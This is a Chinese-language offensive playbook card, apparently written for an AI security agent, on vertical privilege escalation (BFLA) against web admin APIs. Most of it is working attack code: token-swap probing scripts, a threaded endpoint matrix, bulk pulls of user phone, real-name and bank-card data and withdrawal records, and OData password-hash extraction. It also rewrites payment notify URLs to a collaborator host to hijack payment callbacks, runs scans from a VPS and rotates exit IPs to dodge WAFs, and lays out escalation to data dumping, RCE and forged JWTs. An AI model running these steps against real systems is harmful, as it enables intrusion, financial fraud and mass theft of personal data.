---
name: bfla-vertical
aliases: ["普通会员能不能打管理接口", "低权token访问admin通不通", "管理接口只回401怎么办", "越权到后台算不算拿到管理权"]
description: >-
  功能级越权（BFLA / 垂直越权）工序卡。触发：手里有普通会员或只读 token，
  要打 /admin /manage /api/v1/admin 一类管理接口，且匿名票回 401。
  产出：管理端端点表（来源+方法+低权票结果+字节数+数据面标签）与一句「算不算拿到管理权限」。
group: authz
chain_stage: ② 互联网资产权限·功能级
absorbed:
  - rbac-bypass-authz
  - admin-endpoint-privilege-triage
  - admin-backoffice-api-mining
version: 1.0.0
---

# 功能级越权（BFLA / 垂直越权）

## 一、触发信号

- 匿名打 `/api/admin/*`、`/Manage/Get*`、`/admin/v1/*` 一律 401，手里只有一个会员/只读 token。
- 响应是中式信封：`{"code":..,"message":..,"success":..,"total":..}`，带 `total` 说明后端按身份裁数据。
- 前端 bundle 里有 `role`、`permissions`、`authorityId`、`menu` 字样，或后台 SPA 的 chunk 与会员站同域。
- 已经用低权票打进一批「管理端」接口，但说不清那到底是配置面还是用户面。

## 二、判据（先定级，再谈战果）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `bfla-confirmed` | 低权票打管理端点 200，且返回**他人/全站数据**（`total` 大于自己可见条数，或条目里出现非本人 uid），同端点匿名票 401/403；再补一发：管理票与低权票**业务字段集合相同、仅行数不同** = 服务端读了身份但没判角色 | 端点 + 方法 + 低权票字节数 + `total` + 数据面标签（用户面/资金面/配置面） |
| `bfla-unverified` | 200 但只有配置类数据（支付通道、银行名录、菜单、版本号、样式包），零用户零资金 | 标 `配置读权限`，不进报告当「后台」 |
| `bfla-hint` | 状态码或字节数随令牌变化（401→200、0B→86KB），但内容不足以定级 | 记三发对照的码/字节 |
| `false-positive` | 匿名票也 200（那是未授权访问，交 `unauth-exploit`）；低权票与匿名票**字节完全相同**（只是「需登录」）；404 其实是方法不匹配；403 来自前置 IP 闸门 | 记排除原因 |

硬门槛：**只改一个变量**（Authorization），其他头、参数、方法、body 全部固定，否则归因不成立。

## 三、命令

### 3.1 三发对照（无票 / 低权 / 管理票，先证「401 不是终点」）

```bash
export T=<TARGET>
export TL=<LOW_TOKEN>       # 普通会员或只读角色
export TM=<ADMIN_TOKEN>     # 有则填，没有就留空，只做两发对照
for tok in "" "$TL" "$TM"; do
  h=$([ -z "$tok" ] && echo "X-None: 1" || echo "Authorization: Bearer $tok")
  printf '%-12s ' "${tok:0:8}"
  curl -s -o /dev/null -w '%{http_code} %{size_download}B\n' -H "$h" "$T/api/admin/users?current=1&pageSize=1"
done
```

读法：`401 → 200` 且字节数从 0 涨到 KB 级 = 候选；三发字节完全相同 = 仅需登录；低权 200 且 `total` 是四位数以上 = 几乎可以定性。

### 3.2 端点清单：菜单树 + bundle 两份合并（菜单树才是全量）

```bash
mkdir -p dump
curl -s -H "Authorization: Bearer $TL" "$T/admin/v1/system/menu" | jq -r '..|.path? // empty' \
  | grep -v '^$' | sed 's#^/*#/#' > dump/routes.txt
grep -oE '"/admin/v1/[a-zA-Z0-9/_{}-]+"' dump/app.js | tr -d '"' >> dump/routes.txt
sort -u dump/routes.txt -o dump/routes.txt; wc -l dump/routes.txt
```

菜单里常出现前端没渲染的漏网项：`/admin/upgrade`、`/accounts:batchUpdateRole`、`/user/pay_pwd`、`/upload_file`、`/wallet_census`、`/census/*`。

### 3.3 换令牌不换参数的全量遍历（端点 × 方法 × 令牌，落矩阵）

```bash
python3 - <<'PY'
import os, json, hashlib, urllib.request, urllib.error, concurrent.futures as cf
T = os.environ['T']; TL = os.environ.get('TL',''); TM = os.environ.get('TM','')
routes = [l.strip() for l in open('dump/routes.txt') if l.strip()]
toks = {'anon':'', 'low':TL, 'admin':TM}
def probe(route, tok):
    out = []
    for m in ('GET','POST'):
        url = T + route + ('?current=1&pageSize=2' if m=='GET' else '')
        req = urllib.request.Request(url, method=m,
              data=b'{}' if m=='POST' else None,
              headers={'Content-Type':'application/json', **({'Authorization':'Bearer '+tok} if tok else {})})
        try:
            r = urllib.request.urlopen(req, timeout=8); c, b = r.status, r.read()
        except urllib.error.HTTPError as e: c, b = e.code, e.read()
        except Exception: c, b = 0, b''
        out.append((m, route, c, len(b), hashlib.md5(b).hexdigest()[:8]))
    return out
print('method route code bytes md5')
with cf.ThreadPoolExecutor(30) as ex:
    for group in ex.map(lambda r: probe(r, TL), routes):
        for row in group: print(*row)
PY
```

判读（字节数与状态码就是判据本体）：
| 形态 | 含义 |
|---|---|
| 匿名 401 / 低权 200，字节数跃变（KB 级） | 中间件只校验「已认证」→ `bfla-confirmed` 候选 |
| 匿名 1024B / 低权 1024B 完全一致 | 仅需登录，不算越权 |
| 低权 422 / 匿名 401 | 已到 handler，参数校验在鉴权后 → 换真参数再打 |
| 低权 404 / 管理票 200 | 方法不匹配（Furion/ASP.NET 也回 404）→ 补 POST 双打 |
| 低权 500 `invalid connection` | 后端库挂了，不是权限问题 |

矩阵动辄 300+ 请求，不要从办公出口打：把上面的 heredoc 存成 `matrix.py`，`scp dump/routes.txt matrix.py <USER>@<VPS>:~/case/`，再 `ssh <USER>@<VPS> 'cd ~/case && T=<TARGET> TL=<LOW_TOKEN> python3 matrix.py'`，结果 `scp` 回来。命中 429 先停一轮换出口，别把整站 IP 打进 WAF。

### 3.4 定量级（把「管理端控制器」翻译成数据面标签）

```bash
curl -s -H "Authorization: Bearer $TL" "$T/admin/v1/users?current=1&pageSize=200" \
  | jq '{total, n:(.data|length), sample:(.data[0]|keys)}'
curl -s -H "Authorization: Bearer $TL" "$T/admin/v1/withdrawal?current=1&pageSize=5" | head -c 400; echo
```

- 有 `id/phone/real_name/bank_card` = 用户面，可交。
- 有 `order_no/amount/balance/withdraw` = 资金面，可交。
- 只有 `pay_channel/bank_list/notice/version` = 配置面，只能写「配置读权限」。

### 3.5 参数是否进查询（先证 `?id=` 有没有参与查询，再谈 IDOR）

```bash
for id in 1 2 3 100 300; do
  printf '%s ' "$(curl -s -H "Authorization: Bearer $TL" "$T/admin/v1/sys_config?id=$id" | wc -c)"
done; echo
```

`id=1..300` 字节全等 = owner/tenant 从 token 或 Host 派生，`id` 没进查询条件——报告写「参数未参与查询，该面不可达」，不要写「IDOR 已试，不成立」。

### 3.6 配置面的写权限（回调地址改写，用 `<COLLAB>` 收连证明）

```bash
curl -s -H "Authorization: Bearer $TL" "$T/admin/v1/sys_config" | jq 'keys'
curl -s -X POST -H "Authorization: Bearer $TL" -H 'Content-Type: application/json' \
  -d '{"pay_notify_url":"https://<COLLAB>/notify","webhook":"https://<COLLAB>/hook"}' \
  "$T/admin/v1/sys_config/save" -o /dev/null -w 'save=%{http_code}\n'
curl -s -H "Authorization: Bearer $TL" "$T/admin/v1/sys_config" | grep -o '<COLLAB>' | head -2
```

判据：能保存 + 回读生效 + `<COLLAB>` 真收到通知 = 低权票可劫持资金/订单通知（高危）；只保存不生效 = `bfla-hint`。只改测试通道，不改商户真配置，测完改回并回读。

### 补充：api-agent 的可执行细节

> 源卡 `hermes-skills/security/api-agent/SKILL.md`（24021 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**HTTP 发包工具（强制）**

```bash
python {SKILL_ROOT}/scripts/http_test.py --url "<URL>" --method <METHOD> \
  --data '<PAYLOAD>' --headers '{"Key":"Val"}' --cookies "<COOKIE>" \
  --response-filter '<REGEX>' --response-filter-mode line \
  --response-max-lines 80 --show-command --show-summary --include-headers
```

**输出格式**

```json
{
  "agent": "api-agent",
  "coverage": ["broken_access_control", "idor", "sqli", "unknown", "information_disclosure"],
  "checked_endpoints": 56,
  "findings": [
    {
      "vuln_id": "API-001",
      "title": "敏感文件暴露 /.git/ - 完整Git仓库目录公开可访问",
      "type": "information_disclosure",
      "type_zh": "信息泄露",
      "severity": "critical",
      "confidence": "confirmed",
```

### 补充：hunt-api 的可执行细节

> 源卡 `hermes-skills/security/hunt-api/SKILL.md`（14968 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Deadends**

```bash
Append: - [ ] API on <host> <endpoint> -- BOLA/BFLA/mass-assign all enforced;
              extra fields ignored; JWT validated; introspection off
```

### 补充：hunt-api-misconfig 的可执行细节

> 源卡 `hermes-skills/security/hunt-api-misconfig/SKILL.md`（25538 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**OData $filter / $select / $expand WAF-Blacklist Bypass (2024-2026 surface)**

```bash
GET /_api/data/contacts?$filter=startswith(adx_identity_passwordhash,'a')
GET /_api/data/contacts?$filter=startswith(adx_identity_passwordhash,'aa')
```

**API Parameter Pollution**

```bash
# Duplicate params — server may accept first, last, or concatenate:
curl --max-time 30 --connect-timeout 10 "https://target.com/api/users?id=1&id=2&id=3"
curl --max-time 30 --connect-timeout 10 "https://target.com/api/users?id=1&id=2&role=user&role=admin"
# Test different separators:
curl --max-time 30 --connect-timeout 10 "https://target.com/api/users?id=1&id=2"  # standard
curl --max-time 30 --connect-timeout 10 "https://target.com/api/users?id[]=1&id[]=2"  # PHP array syntax
curl --max-time 30 --connect-timeout 10 "https://target.com/api/users[?id=1,2]"  # Rails array
```

**Related Skills & Chains**

```bash
# Detect emulated prepares: force an invalid multibyte sequence
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/api/checkout" \
  -H "Content-Type: application/json" \
  -d '{"product_id":101,"notes":"alice\x99"}'
# If server returns 502/connection-reset instead of 400 → likely emulated prepares crash
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 用户面全量（手机/实名/银行卡） | 计数、去重、抽样落证 | `api-bulk-dump` / `data-exfil-verify` |
| 资金面（订单、提现、余额） | 只读导出，不发起任何资金操作 | `admin-console-postauth` |
| 菜单树全量 + 上传/导出路由 | 找可写点升级为 RCE/持久化 | `admin-panel-gate` → `admin-console-postauth` |
| `/me` 可写 `role/authorityId` | 字段回灌提权 | `mass-assignment-role` |
| token 的 claim 可改（弱 HS256/无验签） | 伪造高权票 | `jwt-bypass` 系列 |
| 全是配置面 | 转交付面：找真正的后台部署位置 | `admin-console-discovery` |

## 五、常见假阴性

1. **只跑 GET**：POST-only action 在 Furion/部分 ASP.NET 路由下**方法不匹配也回 404**，与「action 不存在」无法区分，action 表永远不全。一律 GET+POST 双打。
2. **把 401 当终点**：`[Authorize]` 常常只校验「已认证」。无 token 那批 401 天然不能证明端点受保护。
3. **不拉菜单树**：只信 bundle 会漏掉页面没调用的端点，而菜单表就是端点清单。
4. **把 200 当权限**：`Manage` 一整套 action 可能全是站点配置（88 条支付通道 / 676 条银行 / 82 维护项），零用户数据——「管理端控制器」这名字不等于管理后台。
5. **同一批请求混着改头和参数**：归因不成立，字节差异说不清是谁造成的。
6. **断言「后台不在这些端口」靠感觉**：要拿扫描数据写进报告（N 个端口全 302 到同一 nginx），否则等于没测。

## 六、清理与留痕

- 只发 GET 读；写类（PATCH `/me` 角色字段除外）一律先在假 id / 自建标记对象上验证。
- 矩阵结果落 `evidence/bfla-matrix.tsv`（method/route/code/bytes/md5），报告用作复现附件。
- 每条 confirmed 都要能复现：方法、真参数、原始请求（可直接粘进 Burp Repeater）、对照发（匿名票）。
- 不 DELETE 真实用户、不批量改他人权限；改过的 `/me` 字段改回并读回确认。
- 汇报分三级：`OBSERVED`（看到数据）/`INFERRED`（推断有管理能力）/`UNKNOWN`，不把推断当观测。

## 七、与相邻卡分工

- `idor-bola`：换对象 id（水平），本卡换的是「功能」。
- `tenant-isolation`：换租户标识，属于第三条轴。
- `mass-assignment-role`：靠 body 多塞字段提权，不靠端点选择。
- `admin-panel-gate`：登录口/中间件层面的入口问题——先进得去，才有本卡要打的管理面。
- `unauth-exploit`：匿名就能读的面归它，别混进 BFLA 计分。
- `admin-console-postauth`：拿到后台权限之后按六件事收割。
